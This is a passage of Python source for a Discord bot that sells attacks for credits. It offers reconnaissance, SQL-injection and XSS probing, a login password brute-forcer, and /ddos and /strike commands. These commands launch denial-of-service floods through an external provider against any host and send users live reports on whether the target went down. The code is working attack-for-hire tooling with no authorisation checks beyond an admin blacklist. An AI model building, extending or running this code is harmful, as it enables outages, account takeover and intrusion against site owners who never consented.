    async def headers(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "headers_cost")
        self.bot.db.log_recon(i.user.id, "headers", url, cost)
        r = await grab_headers(url)
        if "error" in r:
            await i.followup.send(embed=e_err("Failed", r["error"]))
            return
        keep = {k: v for k, v in r["headers"].items() if k.lower() in {
            "server", "x-powered-by", "cf-ray", "via", "content-type", "location",
            "x-generator", "x-aspnet-version", "x-cache", "x-frame-options"}}
        e = emb(f"Headers — {r['url']}", f"status `{r['status']}`")
        e.add_field(name="Signature", inline=False,
                    value="\n".join(f"`{k}`: {v[:80]}" for k, v in list(keep.items())[:12]) or "none")
        e.set_footer(text=f"{cost} credits")
        await i.followup.send(embed=e)

    @grp.command(name="dns", description="DNS records for a domain")
    async def dns(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "dns_cost")
        self.bot.db.log_recon(i.user.id, "dns", host, cost)
        e = emb(f"DNS — {host}", f"`{cost}` credits")
        for rtype in ("A", "AAAA", "MX", "TXT", "NS", "CNAME"):
            try:
                async with self.bot.session.get(
                        "https://cloudflare-dns.com/dns-query",
                        params={"name": host, "type": rtype},
                        headers={"accept": "application/dns-json"},
                        timeout=aiohttp.ClientTimeout(total=8)) as r:
                    d = await r.json(content_type=None)
                answers = [a.get("data") for a in d.get("Answer", []) or []]
            except Exception:
                answers = []
            if answers:
                e.add_field(name=rtype, value="\n".join(f"`{a[:80]}`" for a in answers[:6]), inline=False)
        if not e.fields:
            e.description = "No records answered."
        await i.followup.send(embed=e)

    @grp.command(name="subs", description="Find subdomains from certificate logs")
    async def subs(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "sub_cost")
        self.bot.db.log_recon(i.user.id, "subs", host, cost)
        found = set()
        try:
            async with self.bot.session.get(f"https://crt.sh/?q=%25.{host}&output=json",
                                            timeout=aiohttp.ClientTimeout(total=25)) as r:
                for row in await r.json(content_type=None):
                    for name in str(row.get("name_value", "")).splitlines():
                        name = name.strip().lower().lstrip("*.")
                        if name.endswith(host) and len(name) < 80:
                            found.add(name)
        except Exception as exc:
            await i.followup.send(embed=e_err("crt.sh failed", str(exc)))
            return
        if not found:
            await i.followup.send(embed=e_warn("No subdomains found"))
            return
        listing = sorted(found)
        e = emb(f"Subdomains — {host}", f"**{len(listing)}** found · `{cost}` credits")
        e.add_field(name="Results", value="\n".join(f"`{s}`" for s in listing[:40]), inline=False)
        await i.followup.send(embed=e)

    @grp.command(name="tech", description="Guess what the site is built with")
    async def tech(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "tech_cost")
        self.bot.db.log_recon(i.user.id, "tech", url, cost)
        full = as_url(url)
        hits = set()
        try:
            async with self.bot.session.get(full, timeout=aiohttp.ClientTimeout(total=12)) as r:
                blob = " ".join(f"{k}: {v}" for k, v in r.headers.items()).lower()
                body = (await r.text(errors="ignore"))[:60000].lower()
                blob += " " + body
            for name, sigs in TECH_SIGS.items():
                if any(s in blob for s in sigs):
                    hits.add(name)
        except Exception as exc:
            await i.followup.send(embed=e_err("Request failed", str(exc)))
            return
        await i.followup.send(embed=emb(f"Tech — {full}",
            ", ".join(f"`{h}`" for h in sorted(hits)) or "nothing recognised") if hits
            else e_warn("Tech", "No fingerprints matched"))


    @grp.command(name="dirs", description="Look for common hidden paths")
    async def dirs(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "dirs_cost")
        self.bot.db.log_recon(i.user.id, "dirs", url, cost)
        root = as_url(url).rstrip("/")
        hits = []
        sem = asyncio.Semaphore(12)

        async def one(p):
            async with sem:
                try:
                    async with self.bot.session.get(f"{root}/{p}",
                                                    timeout=aiohttp.ClientTimeout(total=8),
                                                    allow_redirects=False) as r:
                        if r.status not in (404, 400):
                            hits.append((p, r.status))
                except Exception:
                    pass

        await asyncio.gather(*(one(p) for p in PATHS))
        if not hits:
            await i.followup.send(embed=e_warn("Directories", "Nothing interesting found"))
            return
        hits.sort(key=lambda x: x[1])
        e = emb(f"Paths — {root}", f"**{len(hits)}** hits · `{cost}` credits")
        e.add_field(name="Results", inline=False,
                    value="\n".join(f"`{s}` /{p}" for p, s in hits[:35]))
        await i.followup.send(embed=e)

    @grp.command(name="ssl", description="Certificate details for a domain")
    async def ssl_cmd(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "ssl_cost")
        self.bot.db.log_recon(i.user.id, "ssl", host, cost)
        try:
            pem = await asyncio.wait_for(asyncio.to_thread(ssl.get_server_certificate, (host, 443)), 12)
            from cryptography import x509
            from cryptography.hazmat.backends import default_backend
            cert = x509.load_pem_x509_certificate(pem.encode(), default_backend())
            e = emb(f"Certificate — {host}", f"`{cost}` credits")
            e.add_field(name="Subject", value=f"`{cert.subject.rfc4514_string()[:200]}`", inline=False)
            e.add_field(name="Issuer", value=f"`{cert.issuer.rfc4514_string()[:200]}`", inline=False)
            e.add_field(name="Expires", value=f"<t:{int(cert.not_valid_after_utc.timestamp())}:R>")
            try:
                sans = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName)
                e.add_field(name="Covers", inline=False,
                            value=", ".join(f"`{n}`" for n in sans.value.get_values_for_type(x509.DNSName)[:15]))
            except Exception:
                pass
        except Exception as exc:
            await i.followup.send(embed=e_err("Could not read certificate", str(exc)))
            return
        await i.followup.send(embed=e)

    @grp.command(name="cors", description="Check for a loose CORS policy")
    async def cors(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "cors_cost")
        self.bot.db.log_recon(i.user.id, "cors", url, cost)
        full = as_url(url)
        try:
            async with self.bot.session.get(full, timeout=aiohttp.ClientTimeout(total=12),
                                            headers={"Origin": "https://evil.example"}) as r:
                allow = r.headers.get("access-control-allow-origin", "none")
                creds = r.headers.get("access-control-allow-credentials", "no")
        except Exception as exc:
            await i.followup.send(embed=e_err("Request failed", str(exc)))
            return
        loose = allow == "*" or "evil.example" in allow
        e = (e_warn if loose else e_ok)(f"CORS — {full}",
            f"Allow-Origin: `{allow}`\nAllow-Credentials: `{creds}`\n\n"
            + ("Loose. Any site can read responses." if loose else "Tight. Only listed origins."))
        e.set_footer(text=f"{cost} credits")
        await i.followup.send(embed=e)


class WebHack(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    async def pay(self, i, key):
        cost = int(self.cfg.get("economy", key, default=20))
        self.bot.economy.charge(i.user.id, cost)
        return cost

    grp = app_commands.Group(name="web", description="Look for holes in a website")

    @grp.command(name="sqli", description="Test for SQL injection holes")
    async def sqli(self, i, url: str):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "sqli_cost")
        self.bot.db.log_recon(i.user.id, "sqli", full, cost)

        try:
            async with self.bot.session.get(full, timeout=aiohttp.ClientTimeout(total=12)) as r:
                base_body = (await r.text(errors="ignore"))[:40000].lower()
                base_len = len(base_body)
        except Exception as exc:
            await i.followup.send(embed=e_err("Target unreachable", str(exc)))
            return

        findings = []
        for payload in SQL_PAYLOADS:
            try:
                async with self.bot.session.get(inject(full, payload),
                                                timeout=aiohttp.ClientTimeout(total=12)) as r:
                    body = (await r.text(errors="ignore"))[:40000].lower()
            except Exception:
                continue
            for sig in SQL_ERRORS:
                if sig in body and sig not in base_body:
                    findings.append((payload, f"error leaked: `{sig}`"))
                    break
            else:
                if abs(len(body) - base_len) > 200:
                    findings.append((payload, f"response changed by {abs(len(body) - base_len)} bytes"))

        if not findings:
            await i.followup.send(embed=e_warn("SQL injection", "No obvious holes in the first parameter."))
            return

        e = emb(f"SQL injection — {full}", f"**{len(findings)}** signal(s) · `{cost}` credits")
        e.add_field(name="Signals", inline=False, value="\n".join(
            f"`{p}` → {why}" for p, why in findings[:8]))
        e.add_field(name="What this means", inline=False,
                    value="The page reacts to quote characters. A real injection is likely but not proven.")
        await i.followup.send(embed=e)

    @grp.command(name="xss", description="Test for cross-site scripting holes")
    async def xss(self, i, url: str):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "xss_cost")
        self.bot.db.log_recon(i.user.id, "xss", full, cost)

        findings = []
        for payload in XSS_PAYLOADS:
            try:
                async with self.bot.session.get(inject(full, payload),
                                                timeout=aiohttp.ClientTimeout(total=12)) as r:
                    body = await r.text(errors="ignore")
            except Exception:
                continue
            if payload in body:
                findings.append((payload, "reflected unescaped"))
            elif payload.replace('"', "&quot;") in body:
                findings.append((payload, "reflected, quotes escaped"))

        if not findings:
            await i.followup.send(embed=e_warn("XSS", "Payloads were not reflected."))
            return

        e = emb(f"XSS — {full}", f"**{len(findings)}** reflection(s) · `{cost}` credits")
        e.add_field(name="Signals", inline=False, value="\n".join(
            f"`{p[:40]}` → {why}" for p, why in findings[:8]))
        e.add_field(name="What this means", inline=False,
                    value="Reflected payloads mean a script can likely run in a victim's browser. "
                          "A stored XSS needs a form, which this cannot test.")
        await i.followup.send(embed=e)

    @grp.command(name="brute", description="Guess a login password")
    @app_commands.describe(
        url="Login page or a basic-auth protected URL",
        username="One username to try",
        userlist="Comma separated usernames (overrides username)",
        wordlist="Comma separated passwords (blank = built in list)",
        user_field="Form field name for the username [username]",
        pass_field="Form field name for the password [password]",
    )
    async def brute(
        self, i, url: str, username: str | None = None, userlist: str | None = None,
        wordlist: str | None = None, user_field: str = "username", pass_field: str = "password",
    ):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "brute_cost")
        self.bot.db.log_recon(i.user.id, "brute", full, cost)

        users = [u.strip() for u in userlist.split(",")] if userlist else [username or "admin"]
        passes = [p.strip() for p in wordlist.split(",")] if wordlist else PASSWORDS
        passes = passes[:60]

        try:
            async with self.bot.session.get(full, timeout=aiohttp.ClientTimeout(total=10)) as r:
                base = await r.text(errors="ignore")
                basic = r.status == 401
        except Exception as exc:
            await i.followup.send(embed=e_err("Target unreachable", str(exc)))
            return

        fail_words = ("invalid", "incorrect", "wrong", "failed", "denied", "try again")
        hit = None
        tried = 0
        sem = asyncio.Semaphore(5)

        async def attempt(user, pw):
            nonlocal hit, tried
            if hit:
                return
            async with sem:
                if hit:
                    return
                tried += 1
                try:
                    if basic:
                        async with self.bot.session.get(full, auth=aiohttp.BasicAuth(user, pw),
                                                        timeout=aiohttp.ClientTimeout(total=8)) as r:
                            if r.status == 200:
                                hit = (user, pw)
                                return
                    else:
                        async with self.bot.session.post(
                                full, data={user_field: user, pass_field: pw},
                                timeout=aiohttp.ClientTimeout(total=10),
                                allow_redirects=True) as r:
                            body = (await r.text(errors="ignore")).lower()
                            if len(body) != len(base) and not any(w in body for w in fail_words):
                                hit = (user, pw)
                except Exception:
                    pass

        for user in users[:6]:
            await asyncio.gather(*(attempt(user, pw) for pw in passes))
            if hit:
                break

        if hit:
            e = e_ok("Password found", f"`{hit[0]}` : `{hit[1]}`")
            e.add_field(name="Target", value=f"`{full}`", inline=False)
        else:
            e = e_warn("No password found", f"Tried `{tried}` combinations across `{len(users)}` user(s).")
            e.add_field(name="Tips", inline=False, value=(
                "Set `user_field` / `pass_field` to the real form field names, "
                "or pass your own `wordlist`. A detection can also be a false positive if the "
                "login page just returns different lengths."))
        e.set_footer(text=f"{cost} credits")
        await i.followup.send(embed=e)


class Attack(commands.Cog):
    MODES = [app_commands.Choice(name="low — cheap warm up", value="low"),
             app_commands.Choice(name="medium — normal hit", value="medium"),
             app_commands.Choice(name="high — strong", value="high"),
             app_commands.Choice(name="nuke — heavy", value="nuke"),
             app_commands.Choice(name="god — maximum", value="god")]

    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    def _precheck(self, i):
        lim = self.cfg.get("limits", default={}) or {}
        if not self.cfg.is_owner(i.user.id):
            cd = int(lim.get("cooldown_seconds", 20))
            left = cd - (time.time() - self.bot.cd.get(i.user.id, 0))
            if left > 0:
                return f"Cooldown, `{left:.0f}s` left."
            mc = int(lim.get("max_concurrent_per_user", 2))
            if self.bot.db.active(i.user.id) >= mc:
                return f"Too many running attacks, limit `{mc}`. Use `/status`."
        return None

    @app_commands.command(name="ddos", description="Hit a website")
    @app_commands.choices(mode=MODES)
    async def ddos(self, i, target: str, mode: app_commands.Choice[str],
                   method: str | None = None, port: app_commands.Range[int, 1, 65535] | None = None):
        if self.cfg.profile == "recon":
            await i.response.send_message(embed=e_err("Attacks are off on this instance"), ephemeral=True)
            return
        md = self.cfg.mode(mode.value)
        if not md:
            await i.followup.send(embed=e_err("Unknown power level"))
            return
        try:
            host, pport = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)), ephemeral=True)
            return
        if self.bot.db.bl_has(host):
            await i.response.send_message(embed=e_err("Blacklisted", f"`{host}`"), ephemeral=True)
            return
        why = self._precheck(i)
        if why:
            await i.response.send_message(embed=e_warn("Wait", why), ephemeral=True)
            return

        fport = port or pport or (443 if mode.value in ("nuke", "god") else 80)
        fmeth = (method or md.get("method") or "UDP").upper()
        if fmeth not in METHODS:
            await i.response.send_message(embed=e_err("Bad method", ", ".join(sorted(METHODS))),
                                          ephemeral=True)
            return
        cost = int(md.get("cost", 0))
        dur = min(int(md.get("duration", 60)), int(self.cfg.get("limits", "max_duration", default=600)))

        e = emb("Confirm this attack", f"**{host}** port `{fport}`")
        e.add_field(name="Power", value=f"`{mode.value}` ({md.get('power')})")
        e.add_field(name="Method", value=f"`{fmeth}`")
        e.add_field(name="Duration", value=f"`{dur}s`")
        e.add_field(name="Price", value="free (owner)" if self.cfg.is_owner(i.user.id) else f"`{cost}` credits")
        e.add_field(name="After you confirm", inline=False,
                    value="The bot DMs you live progress: whether the site answers, how slow, "
                          "and how long it has been down.")
        payload = {"host": host, "port": fport, "method": fmeth, "mode": mode.value,
                   "cost": cost, "duration": dur}
        await i.response.send_message(embed=e, view=ConfirmView(self, i.user, payload))

    @app_commands.command(name="strike", description="Hit every IP of a site at once (double price)")
    @app_commands.choices(mode=MODES)
    async def strike(self, i, target: str, mode: app_commands.Choice[str]):
        if self.cfg.profile == "recon":
            await i.response.send_message(embed=e_err("Attacks are off"), ephemeral=True)
            return
        md = self.cfg.mode(mode.value)
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)), ephemeral=True)
            return
        why = self._precheck(i)
        if why:
            await i.response.send_message(embed=e_warn("Wait", why), ephemeral=True)
            return
        mult = int(self.cfg.get("economy", "strike_multiplier", default=2))
        cost = int(md.get("cost", 0)) * mult
        dur = min(int(md.get("duration", 60)), int(self.cfg.get("limits", "max_duration", default=600)))
        e = emb("Confirm strike", f"Every IP behind **{host}** gets hit at once.")
        e.add_field(name="Power", value=f"`{mode.value}`")
        e.add_field(name="Price", value="free (owner)" if self.cfg.is_owner(i.user.id) else f"`{cost}` credits")
        payload = {"host": host, "port": 80, "method": md.get("method", "UDP"), "mode": mode.value,
                   "cost": cost, "duration": dur, "multi": True}
        await i.response.send_message(embed=e, view=ConfirmView(self, i.user, payload))

    async def launch(self, i, p):
        """Runs after the Confirm button. Charges, fires, watches."""
        self.bot.economy.charge(i.user.id, p["cost"])
        self.bot.cd[i.user.id] = time.time()

        try:
            ips = await resolve(p["host"])
        except BadTarget as exc:
            self.bot.economy.refund(i.user.id, p["cost"])
            await i.followup.send(embed=e_err("DNS failed, refunded", str(exc)))
            return

        targets = ips if p.get("multi") else ips[:1]
        aid = self.bot.db.attack(i.user.id, p["host"], p["port"], p["method"], p["mode"],
                                 p["duration"], p["cost"], self.cfg.get("provider"), "running")

        results = await asyncio.gather(*(
            fire(self.bot.session, self.cfg, ip, p["port"], p["method"], p["duration"])
            for ip in targets))

        if not any(ok for ok, _ in results):
            self.bot.db.attack_status(aid, "failed")
            self.bot.economy.refund(i.user.id, p["cost"])
            await i.followup.send(embed=e_err("Rejected, refunded", f"`{results[0][1][:200]}`"))
            return

        e = e_ok(f"Attack #{aid} running", f"**{p['host']}** → {len(targets)} address(es)")
        e.add_field(name="Port", value=f"`{p['port']}`")
        e.add_field(name="Method", value=f"`{p['method']}`")
        e.add_field(name="Mode", value=f"`{p['mode']}`")
        e.add_field(name="Ends in", value=f"`{p['duration']}s`")
        e.add_field(name="Charged", value="unlimited" if self.cfg.is_owner(i.user.id) else f"`{p['cost']}`")
        e.add_field(name="Live feed", inline=False, value="Check your DMs, progress is sent there.")
        await i.followup.send(embed=e)

        task = asyncio.create_task(self.watch(aid, i.user, p, targets, e))
        self.bot.tasks_map[aid] = task
        task.add_done_callback(lambda _t, k=aid: self.bot.tasks_map.pop(k, None))

        ch = self.bot.get_channel(self.cfg.get("log_channel_id", default=0) or 0)
        if ch:
            try:
                await ch.send(embed=e_info(f"Attack #{aid}",
                    f"{i.user.mention} → `{p['host']}:{p['port']}` `{p['method']}` `{p['mode']}`"))
            except Exception:
                pass

    async def watch(self, aid, user, p, targets, base_embed):
        interval = int(self.cfg.get("attack", "probe_interval", default=15))
        count = int(self.cfg.get("attack", "probe_count", default=2))
        start = time.time()
        ok_probes = fail_probes = 0
        down_seconds = 0
        latencies = []
        worst_status = 0

        try:
            while True:
                for _ in range(count):
                    good, status, ms = await probe_once(self.bot.session, f"http://{p['host']}")
                    latencies.append(ms)
                    if good:
                        ok_probes += 1
                        worst_status = max(worst_status, status)
                    else:
                        fail_probes += 1
                        down_seconds += interval / max(count, 1)

                elapsed = int(time.time() - start)
                remaining = max(0, p["duration"] - elapsed)
                avg = sum(latencies[-6:]) / len(latencies[-6:])

                if fail_probes == 0:
                    state, colour = "UP and answering", OKC
                elif ok_probes == 0:
                    state, colour = "DOWN, not answering", BADC
                else:
                    state, colour = "FLAPPING, unstable", WARNC

                prog = emb(f"Attack #{aid} — {p['host']}", f"Status: **{state}**", colour)
                prog.add_field(name="Elapsed", value=f"`{elapsed}s`")
                prog.add_field(name="Left", value=f"`{remaining}s`")
                prog.add_field(name="Probes ok / failed", value=f"`{ok_probes}` / `{fail_probes}`")
                prog.add_field(name="Avg latency", value=f"`{avg:.0f} ms`")
                prog.add_field(name="Seconds unreachable", value=f"`{down_seconds}`")
                if worst_status:
                    prog.add_field(name="Last HTTP code", value=f"`{worst_status}`")
                try:
                    await user.send(embed=prog)
                except Exception:
                    pass

                if remaining <= 0:
                    break
                await asyncio.sleep(interval)

            if fail_probes and ok_probes == 0:
                verdict = ("WE BROKE IT", BADC,
                           "The site stopped answering entirely while we were hitting it.")
            elif down_seconds > 0:
                verdict = ("PARTIAL", WARNC,
                           "The site dropped in and out. It felt something but held on.")
            else:
                verdict = ("SURVIVED", OKC,
                           "The site never blinked. Needs more power, more time, or a stronger backend.")
            title, colour, note = verdict

            final = emb(f"Attack #{aid} finished — {title}", note, colour)
            final.add_field(name="Target", value=f"`{p['host']}:{p['port']}`")
            final.add_field(name="Duration", value=f"`{p['duration']}s`")
            final.add_field(name="Probes ok / failed", value=f"`{ok_probes}` / `{fail_probes}`")
            final.add_field(name="Seconds unreachable", value=f"`{down_seconds}`")
            final.add_field(name="Charged", value="unlimited" if self.cfg.is_owner(user.id) else f"`{p['cost']}`")
            try:
                await user.send(embed=final)
            except Exception:
                pass
            try:
                base_embed.add_field(name="Result", value=f"**{title}**")
                await base_embed.set_footer(text="finished")
            except Exception:
                pass
            self.bot.db.attack_status(aid, "finished")
        except asyncio.CancelledError:
            self.bot.db.attack_status(aid, "cancelled")
            raise

    @app_commands.command(name="status", description="Your running attacks")
    async def status(self, i):
        rows = self.bot.db.all(
            "SELECT * FROM attacks WHERE user_id=? AND status='running' ORDER BY id DESC", (i.user.id,))
        if not rows:
            await i.response.send_message(embed=e_info("Nothing running"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Running", "\n".join(
            f"`#{r['id']}` {r['target']}:{r['port']} `{r['method']}`" for r in rows)), ephemeral=True)

    @app_commands.command(name="cancel", description="Stop tracking an attack")
    async def cancel(self, i, attack_id: int):
        r = self.bot.db.one("SELECT * FROM attacks WHERE id=?", (attack_id,))
        if not r or r["user_id"] != i.user.id:
            await i.response.send_message(embed=e_err("Not yours"), ephemeral=True)
            return
        t = self.bot.tasks_map.get(attack_id)
        if t:
            t.cancel()
        self.bot.db.attack_status(attack_id, "cancelled")
        await i.response.send_message(embed=e_ok("Stopped", f"#{attack_id}"), ephemeral=True)


class Admin(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    grp = app_commands.Group(name="credits", description="Give and take credits")

    @grp.command(name="give", description="Add credits to someone")
    @admin_only()
    async def give(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 1000000]):
        self.bot.economy.grant(member.id, amount, i.user.id)
        await i.response.send_message(embed=e_ok("Given", f"{member.mention} +**{amount}**"))

    @grp.command(name="take", description="Remove credits")
    @admin_only()
    async def take(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 1000000]):
        self.bot.economy.take(member.id, amount, i.user.id)
        await i.response.send_message(embed=e_ok("Taken", f"{member.mention} -**{amount}**"))

    @grp.command(name="set", description="Set an exact balance")
    @admin_only()
    async def setbal(self, i, member: discord.Member, amount: app_commands.Range[int, 0, 10000000]):
        self.bot.economy.ensure(member.id)
        self.bot.db.setbal(member.id, amount)
        self.bot.db.audit(i.user.id, "credits.set", f"{member.id}={amount}")
        await i.response.send_message(embed=e_ok("Set", f"{member.mention} → **{amount}**"))

    @grp.command(name="reset", description="Back to the starting balance")
    @admin_only()
    async def reset(self, i, member: discord.Member):
        s = int(self.cfg.get("economy", "start_credits", default=50))
        self.bot.economy.ensure(member.id)
        self.bot.db.setbal(member.id, s)
        self.bot.db.audit(i.user.id, "credits.reset", str(member.id))
        await i.response.send_message(embed=e_ok("Reset", f"{member.mention} → **{s}**"))

    @app_commands.command(name="userinfo", description="Everything about one member")
    @admin_only()
    async def userinfo(self, i, member: discord.Member):
        self.bot.economy.ensure(member.id)
        r = self.bot.db.user(member.id)
        a = self.bot.db.atk_totals(member.id)
        c = self.bot.db.recon_totals(member.id)
        e = emb(f"Account — {member}")
        e.add_field(name="Credits", value=r["credits"])
        e.add_field(name="Earned", value=r["earned"])
        e.add_field(name="Spent", value=r["spent"])
        e.add_field(name="Invites", value=r["invites"])
        e.add_field(name="Attacks", value=a["t"])
        e.add_field(name="Attack credits", value=a["s"])
        e.add_field(name="Recon runs", value=c["t"])
        e.add_field(name="Banned", value="yes" if r["banned"] else "no")
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="audit", description="Recent admin actions")
    @admin_only()
    async def audit(self, i):
        rows = self.bot.db.audits(20)
        if not rows:
            await i.response.send_message(embed=e_info("Empty"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Audit", "\n".join(
            f"<t:{r['created_at']}:t> `{r['action']}` <@{r['actor_id']}> {r['detail']}"
            for r in rows)), ephemeral=True)

    bl = app_commands.Group(name="blacklist", description="Targets nobody may attack")

    @bl.command(name="add", description="Block a target")
    @admin_only()
    async def bl_add(self, i, target: str):
        try:
            h, _ = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)))
            return
        self.bot.db.bl_add(h, i.user.id)
        await i.response.send_message(embed=e_ok("Blocked", f"`{h}`"))

    @bl.command(name="remove", description="Unblock")
    @admin_only()
    async def bl_del(self, i, target: str):
        self.bot.db.bl_del(target.lower().strip())
        await i.response.send_message(embed=e_ok("Unblocked", target))

    @bl.command(name="list", description="Show the blocklist")
    @admin_only()
    async def bl_list(self, i):
        rows = self.bot.db.bl_all()
        await i.response.send_message(embed=emb("Blacklist",
            "\n".join(f"`{r['target']}`" for r in rows) or "empty"), ephemeral=True)


class Owner(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    g = app_commands.Group(name="owner", description="Owner controls")

    @g.command(name="brand", description="Change the bot's name, colour, footer and logo")
    @owner_only()
    async def brand(self, i, name: str | None = None, color: str | None = None,
                    footer: str | None = None, thumbnail: str | None = None):
        changed = []
        if name:
            self.cfg.set("brand", "name", value=name); changed.append("name")
        if color:
            try:
                int(color.lstrip("#"), 16)
                self.cfg.set("brand", "color", value=color); changed.append("colour")
            except ValueError:
                pass
        if footer:
            self.cfg.set("brand", "footer", value=footer); changed.append("footer")
        if thumbnail is not None:
            self.cfg.set("brand", "thumbnail", value=thumbnail); changed.append("logo")
        self.cfg.save()
        if changed:
            await self.bot.change_presence(activity=discord.Activity(
                type=discord.ActivityType.watching, name="/help · " + bname()))
        await i.response.send_message(embed=e_ok("Branding saved",
            (", ".join(changed) or "nothing") + "\nPreview below."), ephemeral=True)
        if changed:
            await i.followup.send(embed=emb("Preview", "This is how messages will look."), ephemeral=True)

    @g.command(name="maintenance", description="Freeze or unfreeze everything")
    @owner_only()
    @app_commands.choices(state=[app_commands.Choice(name="on", value="on"),
                                 app_commands.Choice(name="off", value="off")])
    async def maint(self, i, state: app_commands.Choice[str], reason: str = ""):
        on = state.value == "on"
        self.cfg.set("maintenance", value=on)
        self.cfg.set("maintenance_reason", value=reason if on else "")
        self.cfg.save()
        if on:
            for t in list(self.bot.tasks_map.values()):
                t.cancel()
            self.bot.tasks_map.clear()
        await i.response.send_message(embed=(e_warn if on else e_ok)(
            "Maintenance " + state.value.upper(), reason or ""))

    @g.command(name="emergency", description="Instant freeze, one click")
    @owner_only()
    async def emergency(self, i):
        self.cfg.set("maintenance", value=True)
        self.cfg.set("maintenance_reason", value="Emergency shutdown")
        self.cfg.save()
        for t in list(self.bot.tasks_map.values()):
            t.cancel()
        self.bot.tasks_map.clear()
        await i.response.send_message(embed=e_err("EMERGENCY OFF", "`/owner maintenance off` to resume"))

    @g.command(name="provider", description="Change the attack backend or key")
    @owner_only()
    @app_commands.choices(name=[app_commands.Choice(name="cybermoon", value="cybermoon"),
                                app_commands.Choice(name="custom", value="custom"),
                                app_commands.Choice(name="simulate", value="simulate")])
    async def provider(self, i, name: app_commands.Choice[str] | None = None,
                       api_key: str | None = None, url_template: str | None = None):
        ch = []
        if name:
            self.cfg.set("provider", value=name.value); ch.append(name.value)
        if api_key is not None:
            self.cfg.set("provider_api_key", value=api_key); ch.append("key")
        if url_template is not None:
            self.cfg.set("custom_api_url", value=url_template); ch.append("template")
        if ch:
            self.cfg.save()
        await i.response.send_message(embed=emb("Provider",
            f"current `{self.cfg.get('provider')}` · key "
            f"{'set' if self.cfg.get('provider_api_key') else 'unset'}"
            + ("\nchanged: " + ", ".join(ch) if ch else "")), ephemeral=True)

    @g.command(name="reload", description="Reload config and cogs")
    @owner_only()
    async def reload(self, i):
        await i.response.defer(ephemeral=True)
        self.cfg.load()
        fails = []
        for name in COGS:
            if self.bot.get_cog(name):
                try:
                    await self.bot.remove_cog(name)
                    await self.bot.add_cog(globals()[name](self.bot))
                except Exception as exc:
                    fails.append(f"{name}: {exc}")
        await i.followup.send(embed=e_ok("Reloaded", "\n".join(fails) or "ok"), ephemeral=True)

    @g.command(name="setrole", description="Set the access and admin roles")
    @owner_only()
    async def setrole(self, i, access_role: discord.Role | None = None,
                      admin_role: discord.Role | None = None):
        if access_role:
            self.cfg.set("access_role_ids", value=[access_role.id])
        if admin_role:
            self.cfg.set("admin_role_ids", value=[admin_role.id])
        self.cfg.save()
        await i.response.send_message(embed=e_ok("Roles updated",
            f"access `{access_role.id if access_role else 'unchanged'}` · "
            f"admin `{admin_role.id if admin_role else 'unchanged'}`"), ephemeral=True)


class Monitor(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.last = 0.0
        self.tick.start()

    def cog_unload(self):
        self.tick.cancel()

    @tasks.loop(seconds=20)
    async def tick(self):
        mon = self.cfg.get("monitor", default={}) or {}
        if not mon.get("enabled", True):
            return
        cpu, ram = psutil.cpu_percent(interval=None), psutil.virtual_memory().percent
        if cpu < int(mon.get("cpu_threshold", 85)) and ram < int(mon.get("ram_threshold", 85)):
            return
        if time.time() - self.last < int(mon.get("cooldown", 900)):
            return
        self.last = time.time()
        body = (f"CPU `{cpu:.1f}%` · RAM `{ram:.1f}%` · disk "
                f"`{psutil.disk_usage('/').percent:.1f}%`\n`/owner emergency` to freeze")
        for oid in self.cfg.owner_ids:
            try:
                u = self.bot.get_user(oid) or await self.bot.fetch_user(oid)
                await u.send(embed=e_warn("Server under load", body))
            except Exception:
                pass

    @tick.before_loop
    async def before(self):
        await self.bot.wait_until_ready()
        psutil.cpu_percent(interval=None)


class Invites(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg, self.cache = bot, bot.cfg, {}

    async def prime(self, g):
        try:
            self.cache[g.id] = {x.code: (x.uses or 0) for x in await g.invites()}
        except Exception:
            pass

    @commands.Cog.listener()
    async def on_ready(self):
        for g in self.bot.guilds:
            await self.prime(g)

    @commands.Cog.listener()
    async def on_guild_join(self, g):
        await self.prime(g)

    @commands.Cog.listener()
    async def on_member_join(self, m):
        if m.bot:
            return
        self.bot.economy.ensure(m.id)
        before = self.cache.get(m.guild.id, {})
        try:
            invs = await m.guild.invites()
        except Exception:
            invs = []
        who = None
        for inv in invs:
            old = before.get(inv.code)
            if old is not None and (inv.uses or 0) > old:
                who = inv.inviter
                break
        self.cache[m.guild.id] = {x.code: (x.uses or 0) for x in invs}
        if not who or who.bot or who.id == m.id:
            return
        r = int(self.cfg.get("economy", "invite_reward", default=10))
        self.bot.db.invite(who.id)
        self.bot.economy.grant(who.id, r)
        self.bot.db.audit(who.id, "invite.reward", f"{m.id} +{r}")
        ch = self.bot.get_channel(self.cfg.get("log_channel_id", default=0) or 0)
        if ch:
            try:
